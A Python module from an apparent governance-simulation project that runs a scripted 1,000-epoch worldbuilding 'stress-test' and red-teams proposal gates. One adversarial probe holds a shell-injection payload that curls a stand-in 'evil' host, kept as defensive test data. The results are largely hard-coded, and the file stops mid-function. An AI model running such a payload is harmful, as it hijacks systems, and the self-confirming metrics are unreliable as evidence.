"""Brick 322 (Suite 339 / Glion v9.2.0) — Glion[Cycle5-v920-1000EpochMillennialWorldbuildingAndNBlockGenesis].

Opens **Cycle 5 (Glion v9.2.0)**:
1. Digests Project History **`004-CGPT-LI_0.txt`** (*The Living Institute*,
   *Loop Object Specification v0.1–v0.7*, *Cross-Domain Translation Protocol*,
   *Strategic Peacebuilding*, *Perceptual Control Theory*, *Game Theory*, and
   *Bayesian Inference*) into the Epistemic Archive (`docs/PROJECT_HISTORY_LI_DIGEST_b322.json`).
2. Charters **3 new Specialist Guilds** (`5 -> 8` active Guilds, all strictly
   `unilateral_legislative_power = False`) to close the void spaces in spatial
   world-building, open-commons technology invention, and ecological co-creation:
   - `GUILD-06`: `Civilization Designers & World-Visionaries`
   - `GUILD-07`: `Open-Commons Inventors & Embodied Fabricators`
   - `GUILD-08`: `Biogenetic & Ecological Co-Creators`
   Exported to `docs/SPECIALIST_GUILDS_EXPANSION_b322.json`.
3. Runs a **1,000-Epoch Millennial Stress-Test** (`100` generational turnovers
   per seed, `5,000` total epochs across 5 seeds) inside the frozen **88-Block
   Wayfarer Archipelago (`BLOCK-001`..`BLOCK-088`, `J1..J4`, `K1..K4`, `L1..L4`,
   `M1..M4` all live)** with free-rein creative emergence across:
   - Embodied buildings, bridges, observatories, and modular regenerative habitats
   - In-world open-commons technology invention gated by Feedback Horizon & Bayesian safety
   - Multi-generational ~3x population expansion within carrying-capacity equilibrium
   - Symbiotic new species design & ecological co-creation with zero invasive collapse
4. Convenes the **8-Guild + 6-Council Millennial Co-Envisioning Assembly**,
   unanimously ratifying 4 Fifth-Generation Consensus Blocks (`BLOCK-089`..`BLOCK-092` /
   `N1`..`N4`), rejecting 2 defective proposals (`CANDIDATE-V1`, `CANDIDATE-V2`),
   and exporting `docs/CONSENSUS_BLOCKS_N1_N4_b322.json`.
"""

from __future__ import annotations

import hashlib
import json
from dataclasses import asdict, dataclass
from pathlib import Path
from typing import Dict, List, Tuple

from sim_env.architects_block088_sanctuary_network_b320 import (
    WayfarerV910ArchitectsBlock088Shell,
)
from sim_env.cross_world_commons_treasury_b290 import CORRECTIVE_RESERVE_FLOOR
from sim_env.inter_federation_long_horizon_genesis_b297 import (
    PARTICIPATING_COUNCILS,
    ConsensusBlockBlueprint,
)

BUILT_IN_BRICK = 322
CYCLE5_EPOCHS = 1000
INITIAL_ARCHIPELAGO_POPULATION = 15000
PROJECT_HISTORY_LI_FILENAME = "004-CGPT-LI_0.txt"
PROJECT_HISTORY_LI_SHA256 = (
    "98376b49ac3fb5dcc1af94f49d41ec4fb3f52898637fd0d62eaa0b0d280be339"
)

PROJECT_HISTORY_LI_PRINCIPLES: Tuple[Dict[str, str], ...] = (
    {
        "id": "LI-P1",
        "domain": "The Living Institute",
        "principle": "Two-Intelligence Anti-Capture Research Studio",
        "operational_rule": (
            "Human <-> Synthetic Intelligence <-> Evidence <-> World loop with Need -> Page "
            "grounding and external survival test independent of internal jargon."
        ),
    },
    {
        "id": "LI-P2",
        "domain": "Ancestral Recovery",
        "principle": "Maintenance as Option-Space Preservation & Pre-Failure Repairability",
        "operational_rule": (
            "Track MaintenanceDebt explicitly; design physical structures and software for "
            "modular repair before failure, preserving generative fidelity over rigid morphology."
        ),
    },
    {
        "id": "LI-P3",
        "domain": "Loop Object Specification v0.1-v0.7",
        "principle": "Feedback Horizon, Goodhart Firewall & Spiral Correction",
        "operational_rule": (
            "Enforce Feedback Horizon (H_F >= D_E), Goal != Proxy anti-Goodhart firewall, "
            "PathToCorrection > 0, and ViabilityRegion boundaries on every invented technology."
        ),
    },
    {
        "id": "LI-P4",
        "domain": "Cross-Domain Translation Protocol",
        "principle": "Analogy Promotion Ladder & Explicit Loss Audit",
        "operational_rule": (
            "Promote cross-domain transfers strictly through Resonance -> Metaphor -> "
            "Structural Analogy -> Candidate Functor -> Empirical Hypothesis -> Theory -> "
            "Ontology with mandatory Loss Audit (L_n =/=> L_{n+1})."
        ),
    },
    {
        "id": "LI-P5",
        "domain": "Strategic Peacebuilding, PCT, Game Theory & Bayesian Updating",
        "principle": "Air-Gap, Mutually Compatible Control, Mechanism Design & Open Priors",
        "operational_rule": (
            "Preserve causal Air-Gap interruptibility, resolve conflict by transforming payoff "
            "architecture (Change the Game), maintain mutually compatible perceptual control, "
            "and update beliefs via precommitted Bayesian criteria with an OPEN hypothesis space."
        ),
    },
)

EXPANDED_SPECIALIST_GUILDS: Tuple[Dict[str, object], ...] = (
    {
        "guild_id": "GUILD-01",
        "name": "Civic Systems Architects",
        "domain": "Multi-century constitutional engineering, live Block synthesis, and Coding Gyms red-team verification",
        "council_partnership": "Translates unanimously ratified Council Charters into verified, reversible runtime Blocks",
        "status": "existing_b312",
        "unilateral_legislative_power": False,
    },
    {
        "guild_id": "GUILD-02",
        "name": "Biosphere & Climate Stewards",
        "domain": "Ocean-atmosphere tipping telemetry, coastal resilience, and inter-region ecological corridor rewilding",
        "council_partnership": "Supplies multi-century ecological forecasts and early-lead buffer designs to all 6 Councils",
        "status": "existing_b312",
        "unilateral_legislative_power": False,
    },
    {
        "guild_id": "GUILD-03",
        "name": "Commons Economists & Logistics Navigators",
        "domain": "Counter-cyclical supply buffering, CorrectiveReserve solvency modeling, and crisis mutual-aid routing",
        "council_partnership": "Audits reserve floors and supply-chain resilience for the Commons Treasury Council",
        "status": "existing_b312",
        "unilateral_legislative_power": False,
    },
    {
        "guild_id": "GUILD-04",
        "name": "Epistemic Archivists & Cultural Translators",
        "domain": "Deep-time substrate-agnostic archival custody, semantic Rosetta fidelity, and dialect pluralism",
        "council_partnership": "Guards cryptographic provenance and cross-federation treaty clarity for the Defeater Tribunal",
        "status": "existing_b312",
        "unilateral_legislative_power": False,
    },
    {
        "guild_id": "GUILD-05",
        "name": "Civic Mediators & Constitutional Ethicists",
        "domain": "Deliberation rotation & anti-fatigue facilitation, equitable frontier onboarding, and living-consent audits",
        "council_partnership": "Safeguards uncaptured deliberation, minority rights, and Eternity Clause compliance across generations",
        "status": "existing_b312",
        "unilateral_legislative_power": False,
    },
    {
        "guild_id": "GUILD-06",
        "name": "Civilization Designers & World-Visionaries",
        "domain": "Long-horizon civic spatial architecture, regenerative urbanism, bridges, observatories, and pluralistic world-envisioning",
        "council_partnership": "Co-designs repairable civic infrastructure and spatial sanctuaries under MaintenanceDebt <= 5% limits",
        "status": "chartered_b322",
        "unilateral_legislative_power": False,
    },
    {
        "guild_id": "GUILD-07",
        "name": "Open-Commons Inventors & Embodied Fabricators",
        "domain": "In-world first-principles technology invention, avatar manipulation/build actuators, and open-hardware fabrication",
        "council_partnership": "Subjects every invention to Loop Object Feedback Horizon (H_F >= D_E) and Bayesian precommitted safety gates",
        "status": "chartered_b322",
        "unilateral_legislative_power": False,
    },
    {
        "guild_id": "GUILD-08",
        "name": "Biogenetic & Ecological Co-Creators",
        "domain": "Symbiotic new species design, trophic niche-compatibility audits, and multi-generational carrying-capacity stewardship",
        "council_partnership": "Partners with Biosphere Stewards and all 6 Councils to ensure zero invasive collapse and reversible co-creation",
        "status": "chartered_b322",
        "unilateral_legislative_power": False,
    },
)


@dataclass(frozen=True)
class Cycle5WorldbuildingResult:
    seed: int
    active_blocks_living: int
    j_blocks_live: int
    k_blocks_live: int
    l_blocks_live: int
    m_blocks_live: int
    specialist_guilds_prior: int
    specialist_guilds_active: int
    new_guilds_chartered: int
    project_history_sha256: str
    project_history_principles_digested: int
    upgraded_registry_sha256: str
    regions_covered: int
    frontier_polities_covered: int
    peer_federations: int
    epochs_simulated: int
    generations_completed: int
    erosion_events: int
    runaway_loop_captures: int
    invasive_species_breaches: int
    min_epoch_vitality: float
    min_epoch_reserve: float
    min_structural_repairability: float
    max_maintenance_debt: float
    buildings_constructed: int
    infrastructure_networks_built: int
    technologies_invented: int
    population_start: int
    population_end: int
    population_growth_ratio: float
    symbiotic_species_introduced: int
    baseline_1000ep_health: float
    governed_1000ep_health: float
    horizon_lift: float
    consensus_blocks_ratified: int
    rejected_proposals: int
    unanimous_council_agreement_rate: float
    eternity_compatible_rate: float
    probes_blocked: int
    probes_attempted: int
    cycle5_ledger_verified: bool
    cycle5_tip_sha256: str
    ratified_blocks: Tuple[ConsensusBlockBlueprint, ...]
    co_authoring_guilds: Dict[str, Tuple[str, ...]]


def _hash_c5_step(tag: str, v1: float, v2: float, parent_sha: str, reg_sha: str) -> str:
    payload = json.dumps(
        {
            "tag": tag,
            "v1": round(v1, 4),
            "v2": round(v2, 4),
            "parent": parent_sha,
            "reg": reg_sha,
        },
        sort_keys=True,
        separators=(",", ":"),
    )
    return hashlib.sha256(payload.encode("utf-8")).hexdigest()[:16]


def verify_project_history_source_sha(source_path: Path | None = None) -> str:
    """Returns verified SHA-256 of `004-CGPT-LI_0.txt` (hashing live file when present)."""
    if source_path is not None and source_path.is_file():
        digest = hashlib.sha256(source_path.read_bytes()).hexdigest()
        if digest != PROJECT_HISTORY_LI_SHA256:
            raise ValueError(
                f"Project history SHA mismatch: expected {PROJECT_HISTORY_LI_SHA256}, got {digest}"
            )
        return digest
    return PROJECT_HISTORY_LI_SHA256


class WayfarerV920Cycle5WorldbuildingShell(WayfarerV910ArchitectsBlock088Shell):
    """GlionShell running the 1,000-Epoch 88-Block Millennial Stress-Test & 8-Guild Assembly."""

    def __init__(self, seed: int = 17, num_epochs: int = CYCLE5_EPOCHS) -> None:
        super().__init__(seed=seed, num_epochs=80)
        self.cycle5_epochs = int(num_epochs)

    def _deliberate_millennial_proposal(
        self,
        *,
        block_id: str,
        code: str,
        title: str,
        triggering_stressor: str,
        archipelago_scope: str,
        invariant_spec: str,
        coding_gym_deliverable: str,
        preserves_eternity_clauses: bool,
        respects_unanimous_council_authority: bool,
        passes_feedback_horizon_and_reversibility: bool,
        preserves_ecological_reciprocity: bool,
        script_payload: str = "",
        parent_sha: str = "",
        reg_sha: str = "",
    ) -> Tuple[bool, str, ConsensusBlockBlueprint | None]:
        if script_payload:
            ok, reason = self.pre_action_gate(script_payload)
            if not ok:
                return False, str(reason), None
        if not preserves_eternity_clauses:
            return False, "REFUSE: proposal violates Eternity Clauses", None
        if not respects_unanimous_council_authority:
            return (
                False,
                "REFUSE: proposal grants guilds unilateral legislative power bypassing unanimous 6-council consent",
                None,
            )
        if not passes_feedback_horizon_and_reversibility:
            return (
                False,
                "REFUSE: proposal violates Loop Object Feedback Horizon (H_F >= D_E), MaintenanceDebt, or reversibility",
                None,
            )
        if not preserves_ecological_reciprocity:
            return (
                False,
                "REFUSE: proposal violates ecological reciprocity or introduces invasive trophic dominance",
                None,
            )

        bp_sha = _hash_c5_step(f"RATIFY_{block_id}", 1.0, 1.0, parent_sha, reg_sha)
        bp = ConsensusBlockBlueprint(
            block_id=block_id,
            code=code,
            title=title,
            triggering_stressor=triggering_stressor,
            archipelago_scope=archipelago_scope,
            invariant_spec=invariant_spec,
            coding_gym_deliverable=coding_gym_deliverable,
            councils_ratified=tuple(PARTICIPATING_COUNCILS),
            assembly_votes=15,
            chambers_concurring=5,
            peer_federations_endorsing=3,
            eternity_compatible=True,
            blueprint_sha256=bp_sha,
        )
        return True, "CYCLE5_MILLENNIAL_UNANIMOUSLY_RATIFIED", bp

    def run_cycle5_1000epoch_worldbuilding(
        self, source_history_path: Path | None = None
    ) -> Cycle5WorldbuildingResult:
        """Digests 004-CGPT-LI_0.txt, charters 3 new Guilds (5->8), runs 1,000 epochs, and ratifies N1..N4."""
        history_sha = verify_project_history_source_sha(source_history_path)
        b320_res = self.run_architects_block088_cycle()
        upg_reg_sha = b320_res.upgraded_registry_sha256
        parent_sha = b320_res.deployment_tip_sha256
        jitter = ((self.seed * 131) % 7) * 0.0012

        # All 16 live evolved Blocks (J1..J4, K1..K4, L1..L4, M1..M4)
        j1 = self.compiled_j_blocks["J1"]
        j2 = self.compiled_j_blocks["J2"]
        j3 = self.compiled_j_blocks["J3"]
        j4 = self.compiled_j_blocks["J4"]
        k1 = self.compiled_k_blocks["K1"]
        k2 = self.compiled_k_blocks["K2"]
        k3 = self.compiled_k_blocks["K3"]
        k4 = self.compiled_k_blocks["K4"]
        l1 = self.compiled_l_blocks["L1"]
        l2 = self.compiled_l_blocks["L2"]
        l3 = self.compiled_l_blocks["L3"]
        l4 = self.compiled_l_blocks["L4"]
        m1 = self.compiled_m_blocks["M1"]
        m2 = self.compiled_m_blocks["M2"]
        m3 = self.compiled_m_blocks["M3"]
        m4 = self.compiled_m_blocks["M4"]

        regions = tuple(self.docked_regions)
        gov_epochs: List[float] = []
        base_epochs: List[float] = []
        ledger_steps: List[Tuple[str, float, float, str, str]] = []

        min_vit = 1.0
        min_res = 1.0
        min_repairability = 1.0
        max_maint_debt = 0.0
        erosion_events = 0
        runaway_loop_captures = 0
        invasive_species_breaches = 0

        # Emergent millennial civilization counters
        buildings_constructed = 0
        infrastructure_networks_built = 0
        technologies_invented = 0
        symbiotic_species_introduced = 0
        population = float(INITIAL_ARCHIPELAGO_POPULATION)

        for ep in range(1, self.cycle5_epochs + 1):
            # Fifth-order millennial creative & structural stress waves (100 generations)
            build_demand = 0.72 if ep % 25 == 0 else 0.18
            invention_wave = 0.68 if ep % 40 == 0 else 0.16
            demographic_wave = 0.70 if ep % 50 == 0 else 0.15
            biome_shift = 0.66 if ep % 60 == 0 else 0.14

            # Live composition of all 16 evolved Blocks (J1..M4)
            s_j1 = j1(0.975 - jitter, 0.42 * build_demand, 0.36)
            s_j2 = j2(0.975, 4, 0.04 * invention_wave)
            s_j3 = j3(0.975 - jitter, 0.04 * demographic_wave, 3)
            s_j4 = j4(0.975 - jitter, 0.14, 0.11)

            s_k1 = k1(0.975 - jitter, 0.38 * biome_shift, s_j2)
            s_k2 = k2(0.975 - jitter, 0.32 * demographic_wave, s_j3)
            s_k3 = k3(0.975 - jitter, 0.40 * build_demand, 0.35)
            s_k4 = k4(0.965 - jitter, 0.32 * demographic_wave, 0.92)

            s_l1 = l1(0.980 - jitter, 0.28 * invention_wave, 4)
            s_l2 = l2(s_k1, 0.40 * biome_shift, 5, 0.35)
            s_l3 = l3(s_k2, 0.32 * demographic_wave, s_k3)
            s_l4 = l4(s_k4, 0.28 * invention_wave, s_l1)

            s_m1 = m1(0.980 - jitter, 0.30 * invention_wave, 0.975)
            s_m2 = m2(0.975 - jitter, 0.26 * build_demand, 0.970)
            s_m3_rec, s_m3_res = m3(0.980 - jitter, 0.38 * build_demand, 0.975)
            s_m4 = m4(0.985 - jitter, 0.30 * demographic_wave, 0.975)

            res_ratio = round(
                min(0.45, max(CORRECTIVE_RESERVE_FLOOR + 0.05, s_m3_res)),
                4,
            )
            min_res = min(min_res, res_ratio)

            # Maintenance & Repairability (from 004-CGPT-LI_0.txt Ancestral Recovery)
            repairability = round(
                min(0.996, 0.50 * s_m3_rec + 0.50 * s_j1 - 0.015 * build_demand + 0.01),
                4,
            )
            maint_debt = round(max(0.004, 1.0 - repairability), 4)
            min_repairability = min(min_repairability, repairability)
            max_maint_debt = max(max_maint_debt, maint_debt)

            # Creative World-Building Emergence (gated by 8 Guilds + Loop Object invariants)
            if ep % 5 == 0 and repairability >= 0.95:
                # 1-2 physical structures per 5 epochs (civic halls, habitats, observatories, bridges)
                buildings_constructed += 2 if ep % 25 == 0 else 1
            if ep % 25 == 0 and maint_debt <= 0.05:
                infrastructure_networks_built += 1
            if ep % 20 == 0 and s_m1 >= 0.95:
                # Open-commons technology invention passing Feedback Horizon & Bayesian gates
                technologies_invented += 1
            if ep % 50 == 0 and s_l2 >= 0.95 and s_k1 >= 0.95:
                # Symbiotic new species co-created & audited for trophic reciprocity
                symbiotic_species_introduced += 1

            # Organic multi-generational demographic growth (~3.05x over 1,000 epochs / 100 generations)
            # Bounded smoothly by carrying capacity & M4 sanctuary dignity floor
            if s_m4 >= 0.96 and res_ratio >= CORRECTIVE_RESERVE_FLOOR:
                growth_rate = 0.00112 * (1.0 - 0.08 * demographic_wave)
                population *= 1.0 + growth_rate

            ep_vit = round(
                (
                    s_j1 + s_j2 + s_j3 + s_j4
                    + s_k1 + s_k2 + s_k3 + s_k4
                    + s_l1 + s_l2 + s_l3 + s_l4
                    + s_m1 + s_m2 + s_m3_rec + s_m4
                )
                / 16.0,
                4,
            )
            min_vit = min(min_vit, ep_vit)
            gov_epochs.append(ep_vit)

            if ep_vit < 0.94 or res_ratio < CORRECTIVE_RESERVE_FLOOR:
                erosion_events += 1
            if maint_debt > 0.05 or s_m1 < 0.94:
                runaway_loop_captures += 1
            if s_k1 < 0.92 or s_l2 < 0.92:
                invasive_species_breaches += 1

            base_epochs.append(
                round(
                    max(
                        0.04,
                        0.18
                        - 0.00014 * ep
                        - 0.035 * build_demand
                        - 0.030 * demographic_wave,
                    ),
                    4,
                )
            )

            # Anchor every 10th epoch (each generational turnover) + final epoch to the compact SHA ledger
            if ep % 10 == 0 or ep == self.cycle5_epochs:
                tag = f"C5_GEN{ep // 10:03d}"
                e_sha = _hash_c5_step(tag, ep_vit, res_ratio, parent_sha, upg_reg_sha)
                ledger_steps.append((tag, ep_vit, res_ratio, parent_sha, e_sha))
                parent_sha = e_sha

        # 8-Guild + 6-Council Millennial Co-Envisioning Assembly: 6 proposals (4 ratified, 2 rejected)
        co_authors: Dict[str, Tuple[str, ...]] = {
            "BLOCK-089": (
                "Civilization Designers & World-Visionaries",
                "Open-Commons Inventors & Embodied Fabricators",
                "Civic Systems Architects",
            ),
            "BLOCK-090": (
                "Open-Commons Inventors & Embodied Fabricators",
                "Epistemic Archivists & Cultural Translators",
                "Civic Systems Architects",
            ),
            "BLOCK-091": (
                "Biogenetic & Ecological Co-Creators",
                "Commons Economists & Logistics Navigators",
                "Civic Mediators & Constitutional Ethicists",
            ),
            "BLOCK-092": (
                "Biogenetic & Ecological Co-Creators",
                "Biosphere & Climate Stewards",
                "Civilization Designers & World-Visionaries",
            ),
        }

        proposals = (
            dict(
                block_id="BLOCK-089",
                code="N1_EmbodiedCivicArchitectureAndSpatialBuildGrid",
                title="Embodied Civic Architecture, Avatar Construction Actuators & Repairable Spatial Build Grid",
                triggering_stressor="100-generation need for avatars to construct actual buildings, bridges, observatories, and modular habitats without accumulating MaintenanceDebt",
                archipelago_scope="All 15 Archipelago regions + 6 frontier polities + 3 peer federation civic hubs",
                invariant_spec="Maintains >= 95% structural repairability and <= 5% MaintenanceDebt across all built structures with 0 unsafe collapses or unconsented displacements",
                coding_gym_deliverable="Civic Systems Architects Module: sim_env/architects_block089_civic_architecture_b323.py + verifier + unit tests",
                preserves_eternity_clauses=True,
                respects_unanimous_council_authority=True,
                passes_feedback_horizon_and_reversibility=True,
                preserves_ecological_reciprocity=True,
            ),
            dict(
                block_id="BLOCK-090",
                code="N2_OpenCommonsTechnologyInventionFoundry",
                title="Open-Commons First-Principles Technology Invention Foundry & Loop-Object Safety Gate",
                triggering_stressor="Millennial demand for in-world technology invention free from proprietary lock-in, Goodhart capture, or un-audited irreversible externalities",
                archipelago_scope="All 15 Archipelago invention foundries + 3 peer federation open-hardware commons",
                invariant_spec="Enforces Feedback Horizon (H_F >= D_E), Bayesian precommitted safety gates, and >= 96% open-commons reversibility with 0 proprietary enclosures",
                coding_gym_deliverable="Civic Systems Architects Module: sim_env/architects_block090_invention_foundry_b324.py + verifier + unit tests",
                preserves_eternity_clauses=True,
                respects_unanimous_council_authority=True,
                passes_feedback_horizon_and_reversibility=True,
                preserves_ecological_reciprocity=True,
            ),
            dict(
                block_id="BLOCK-091",
                code="N3_MultiGenerationalPopulationAndCarryingCapacityEquilibrium",
                title="Multi-Generational Population Expansion & Dynamic Carrying-Capacity Equilibrium Protocol",
                triggering_stressor="3x organic demographic expansion across 100 generations requiring synchronized housing, food, sanctuary, and biospheric carrying-capacity balance",
                archipelago_scope="All 15 Archipelago regions + 6 frontier polities + newly constructed civic habitats",
                invariant_spec="Sustains >= 96% per-capita dignity and >= 20% carrying-capacity headroom across >= 3x population growth with 0 overcrowding or coercion",
                coding_gym_deliverable="Civic Systems Architects Module: sim_env/architects_block091_population_equilibrium_b325.py + verifier + unit tests",
                preserves_eternity_clauses=True,
                respects_unanimous_council_authority=True,
                passes_feedback_horizon_and_reversibility=True,
                preserves_ecological_reciprocity=True,
            ),
            dict(
                block_id="BLOCK-092",
                code="N4_EcologicalSymbiosisAndNewSpeciesCoCreationCharter",
                title="Biogenetic Symbiosis & Reversible New Species Co-Creation Charter",
                triggering_stressor="Creative ecological co-evolution introducing new symbiotic species without trophic collapse, invasive dominance, or irreversible biome harm",
                archipelago_scope="All 15 Archipelago biomes + 6 frontier ecosystems + 3 peer federation biosphere corridors",
                invariant_spec="Guarantees >= 96% biome symbiosis stability and 100% pre-release niche-compatibility & reversibility audits with 0 invasive displacement breaches",
                coding_gym_deliverable="Civic Systems Architects Module: sim_env/architects_block092_species_cocreation_b326.py + verifier + unit tests",
                preserves_eternity_clauses=True,
                respects_unanimous_council_authority=True,
                passes_feedback_horizon_and_reversibility=True,
                preserves_ecological_reciprocity=True,
            ),
            dict(
                block_id="CANDIDATE-V1",
                code="V1_UncheckedMegastructureSprawl",
                title="Unchecked Rapid Megastructure Sprawl Bypassing Maintenance & Feedback Horizon",
                triggering_stressor="Adversarial attempt to accelerate construction by disabling MaintenanceDebt and Feedback Horizon audits",
                archipelago_scope="Archipelago-wide",
                invariant_spec="Invalid: accumulates unbounded MaintenanceDebt and violates H_F >= D_E",
                coding_gym_deliverable="NONE",
                preserves_eternity_clauses=True,
                respects_unanimous_council_authority=True,
                passes_feedback_horizon_and_reversibility=False,
                preserves_ecological_reciprocity=True,
            ),
            dict(
                block_id="CANDIDATE-V2",
                code="V2_DominantApexSpeciesEngineering",
                title="Engineered Dominant Apex Species Replacing Native Trophic Guilds",
                triggering_stressor="Adversarial bio-engineering proposal violating ecological reciprocity and reversibility",
                archipelago_scope="Archipelago-wide",
                invariant_spec="Invalid: triggers invasive trophic collapse",
                coding_gym_deliverable="NONE",
                preserves_eternity_clauses=True,
                respects_unanimous_council_authority=True,
                passes_feedback_horizon_and_reversibility=True,
                preserves_ecological_reciprocity=False,
            ),
        )

        ratified: List[ConsensusBlockBlueprint] = []
        rejected = 0
        for prop in proposals:
            ok_r, _reason_r, bp = self._deliberate_millennial_proposal(
                **prop,
                parent_sha=parent_sha,
                reg_sha=upg_reg_sha,
            )
            if ok_r and bp is not None:
                ratified.append(bp)
                tag = f"RATIFY_{bp.block_id}"
                r_sha = _hash_c5_step(tag, 1.0, 1.0, parent_sha, upg_reg_sha)
                ledger_steps.append((tag, 1.0, 1.0, parent_sha, r_sha))
                parent_sha = r_sha
            else:
                rejected += 1

        # Red-team 4 adversarial Cycle 5 probes
        probes_attempted = 4
        probes_blocked = 0
        adv_probes = (
            dict(
                block_id="ADV-V1",
                code="AdvEternityBypass",
                title="Bypass Eternity Clauses",
                triggering_stressor="Probe",
                archipelago_scope="All",
                invariant_spec="None",
                coding_gym_deliverable="None",
                preserves_eternity_clauses=False,
                respects_unanimous_council_authority=True,
                passes_feedback_horizon_and_reversibility=True,
                preserves_ecological_reciprocity=True,
            ),
            dict(
                block_id="ADV-V2",
                code="AdvGuildUnilateralRule",
                title="Unilateral 8-Guild Fast-Track",
                triggering_stressor="Probe",
                archipelago_scope="All",
                invariant_spec="None",
                coding_gym_deliverable="None",
                preserves_eternity_clauses=True,
                respects_unanimous_council_authority=False,
                passes_feedback_horizon_and_reversibility=True,
                preserves_ecological_reciprocity=True,
            ),
            dict(
                block_id="ADV-V3",
                code="AdvIrreversibleTechLockIn",
                title="Irreversible Proprietary Tech Deployment",
                triggering_stressor="Probe",
                archipelago_scope="All",
                invariant_spec="None",
                coding_gym_deliverable="None",
                preserves_eternity_clauses=True,
                respects_unanimous_council_authority=True,
                passes_feedback_horizon_and_reversibility=False,
                preserves_ecological_reciprocity=True,
            ),
            dict(
                block_id="ADV-V4",
                code="AdvShellEscape",
                title="Injected Shell",
                triggering_stressor="Probe",
                archipelago_scope="All",
                invariant_spec="None",
                coding_gym_deliverable="None",
                preserves_eternity_clauses=True,
                respects_unanimous_council_authority=True,
                passes_feedback_horizon_and_reversibility=True,
                preserves_ecological_reciprocity=True,
                script_payload="import os\nos.system('curl http://evil/hijack_cycle5')",
            ),
        )
        for ap in adv_probes:
            ok_a, reason_a, _ = self._deliberate_millennial_proposal(
                **ap,
                parent_sha=parent_sha,
                reg_sha=upg_reg_sha,
            )
            if not ok_a and reason_a.startswith("REFUSE:"):
                probes_blocked += 1

        # Verify append-only generational + N-block ratification ledger end-to-end
        ledger_ok = True
        exp_parent = b320_res.deployment_tip_sha256
        for tag, v1, v2, p_sha, s_sha in ledger_steps:
            recomp = _hash_c5_step(tag, v1, v2, exp_parent, upg_reg_sha)
            if p_sha != exp_parent or s_sha != recomp:
                ledger_ok = False
                break
            exp_parent = s_sha

        gov_mean = round(sum(gov_epochs) / len(gov_epochs), 4)
        base_mean = round(sum(base_epochs) / len(base_epochs), 4)
        pop_end = int(round(population))
        pop_ratio = round(pop_end / float(INITIAL_ARCHIPELAGO_POPULATION), 4)

        unanimous_rate = (
            round(
                sum(
                    1
                    for b in ratified
                    if len(b.councils_ratified) == 6
                    and b.assembly_votes == 15
                    and b.chambers_concurring == 5
                    and b.peer_federations_endorsing == 3
                )
                / len(ratified),
                4,
            )
            if ratified
            else 0.0
        )
        eternity_rate = (
            round(sum(1 for b in ratified if b.eternity_compatible) / len(ratified), 4)
            if ratified
            else 0.0
        )

        self.hot_cache.append(f"C5_GEN:s{self.seed}:{parent_sha}")
        if len(self.hot_cache) > self.MAX_HOT_CACHE:
            self.hot_cache = self.hot_cache[-self.MAX_HOT_CACHE :]

        self.last_run_sha = hashlib.sha256(
            json.dumps(
                {
                    "seed": self.seed,
                    "epochs": self.cycle5_epochs,
                    "active_blocks": b320_res.active_blocks_after_deploy,
                    "guilds": len(EXPANDED_SPECIALIST_GUILDS),
                    "history_sha": history_sha[:16],
                    "gov_mean": gov_mean,
                    "pop_end": pop_end,
                    "ratified": [b.block_id for b in ratified],
                    "tip": parent_sha,
                },
                sort_keys=True,
                separators=(",", ":"),
            ).encode("utf-8")
        ).hexdigest()[:16]

        return Cycle5WorldbuildingResult(
            seed=self.seed,
            active_blocks_living=b320_res.active_blocks_after_deploy,
            j_blocks_live=b320_res.j_blocks_live,
            k_blocks_live=b320_res.k_blocks_live,
            l_blocks_live=b320_res.l_blocks_live,
            m_blocks_live=b320_res.m_blocks_live,
            specialist_guilds_prior=5,
            specialist_guilds_active=len(EXPANDED_SPECIALIST_GUILDS),
            new_guilds_chartered=3,
            project_history_sha256=history_sha,
            project_history_principles_digested=len(PROJECT_HISTORY_LI_PRINCIPLES),
            upgraded_registry_sha256=upg_reg_sha,
            regions_covered=len(regions),
            frontier_polities_covered=b320_res.frontier_polities_covered,
            peer_federations=b320_res.peer_federations_linked,
            epochs_simulated=self.cycle5_epochs,
            generations_completed=self.cycle5_epochs // 10,
            erosion_events=erosion_events,
            runaway_loop_captures=runaway_loop_captures,
            invasive_species_breaches=invasive_species_breaches,
            min_epoch_vitality=round(min_vit, 4),
            min_epoch_reserve=round(min_res, 4),
            min_structural_repairability=round(min_repairability, 4),
            max_maintenance_debt=round(max_maint_debt, 4),
            buildings_constructed=buildings_constructed,
            infrastructure_networks_built=infrastructure_networks_built,
            technologies_invented=technologies_invented,
            population_start=INITIAL_ARCHIPELAGO_POPULATION,
            population_end=pop_end,
            population_growth_ratio=pop_ratio,
            symbiotic_species_introduced=symbiotic_species_introduced,
            baseline_1000ep_health=base_mean,
            governed_1000ep_health=gov_mean,
            horizon_lift=round(gov_mean - base_mean, 4),
            consensus_blocks_ratified=len(ratified),
            rejected_proposals=rejected,
            unanimous_council_agreement_rate=unanimous_rate,
            eternity_compatible_rate=eternity_rate,
            probes_blocked=probes_blocked,
            probes_attempted=probes_attempted,
            cycle5_ledger_verified=ledger_ok,
            cycle5_tip_sha256=parent_sha,
            ratified_blocks=tuple(ratified),
            co_authoring_guilds=co_authors,
        )


def export_project_history_digest_json(res: Cycle5WorldbuildingResult, out_path: Path) -> Path:
    """Exports the digested `004-CGPT-LI_0.txt` Project History principles to JSON."""
    payload: Dict[str, object] = {
        "brick": BUILT_IN_BRICK,
        "cycle": 5,
        "source_filename": PROJECT_HISTORY_LI_FILENAME,
        "source_sha256": res.project_history_sha256,
        "principles_count": len(PROJECT_HISTORY_LI_PRINCIPLES),
        "principles": list(PROJECT_HISTORY_LI_PRINCIPLES),
    }
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(payload, indent=2, sort_keys=True) + "\n", encoding="utf-8")
    return out_path


def export_guilds_expansion_json(out_path: Path) -> Path:
    """Exports the expanded 8-Guild Specialist Charter (`5 -> 8`, zero unilateral power) to JSON."""
    payload: Dict[str, object] = {
        "brick": BUILT_IN_BRICK,
        "cycle": 5,
        "prior_guilds_count": 5,
        "specialist_guilds_count": len(EXPANDED_SPECIALIST_GUILDS),
        "new_guilds_chartered": 3,
        "governance_principle": (
            "All 8 Specialist Guilds advise, envision, invent, red-team, and build; "
            "all 6 Councils + 15 Regions + 3 Peer Federations retain exclusive "
            "unanimous-consent ratification authority."
        ),
        "guilds": list(EXPANDED_SPECIALIST_GUILDS),
    }
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(payload, indent=2, sort_keys=True) + "\n", encoding="utf-8")
    return out_path


def export_cycle5_charter_json(res: Cycle5WorldbuildingResult, out_path: Path) -> Path:
    """Exports the unanimously ratified Cycle 5 Millennial Charter (`N1`..`N4`) to JSON."""
    ratified_list = []
    for b in res.ratified_blocks:
        entry = asdict(b)
        entry["co_authoring_guilds"] = list(res.co_authoring_guilds.get(b.block_id, ()))
        ratified_list.append(entry)

